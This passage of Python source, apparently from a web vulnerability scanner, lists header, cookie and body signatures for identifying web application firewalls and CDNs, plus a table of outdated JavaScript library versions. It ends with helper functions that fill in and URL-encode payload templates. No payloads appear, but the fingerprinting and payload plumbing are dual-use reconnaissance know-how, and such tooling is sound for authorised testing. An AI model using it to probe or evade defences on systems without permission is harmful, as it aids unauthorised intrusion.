    {"name": "Amazon CloudFront", "headers": [("x-amz-cf-id", r".+"), ("via", r"CloudFront")]},
    {"name": "Barracuda", "headers": [("server", r"barracuda")], "body": [r"Barracuda Networks"]},
    {"name": "FortiWeb", "headers": [("server", r"fortiweb")], "body": [r"FortiWeb"]},
    {"name": "Citrix NetScaler", "cookies": [r"^NSC_", r"citrix_ns_id"], "headers": [("via", r"NS-CACHE")]},
    {"name": "Wallarm", "headers": [("server", r"nginx-wallarm")]},
    {"name": "Radware", "headers": [("server", r"rdwr"), ("x-rdwr", r".+")]},
    {"name": "Azure Front Door", "headers": [("x-azure-ref", r".+"), ("x-fd-int-roxy-purgeid", r".+")]},
    {"name": "Google Cloud", "headers": [("server", r"Google Frontend|gws")]},
    {"name": "StackPath", "headers": [("server", r"stackpath")]},
]

RETIRED_JS = [
    ("jQuery", r"jquery[-.]([\d.]+)", (0, 0, 0), (1, 12, 4)),
    ("Bootstrap", r"bootstrap[/-]([\d.]+)", (3, 0, 0), (3, 4, 1)),
    ("AngularJS", r"angular(?:\.min)?\.js", (0, 0, 0), (1, 8, 0)),
    ("Lodash", r"lodash[.-]([\d.]+)", (0, 0, 0), (4, 17, 21)),
    ("Moment.js", r"moment[.-]([\d.]+)", (0, 0, 0), (2, 29, 4)),
]


def version_tuple(text: str) -> tuple[int, ...]:
    if not text:
        return ()
    parts = re.findall(r"\d+", text)[:4]
    return tuple(int(p) for p in parts)


def render(payload: str, **values: str) -> str:
    out = payload
    for key, value in values.items():
        out = out.replace("{" + key + "}", str(value))
        out = out.replace("{{" + key + "}}", str(value))
    return out


def url_encode_payload(payload: str, mode: str = "component") -> str:
    if mode == "component":
        return urllib.parse.quote(payload, safe="")
    if mode == "query":
        return urllib.parse.quote_plus(payload)
    return payload
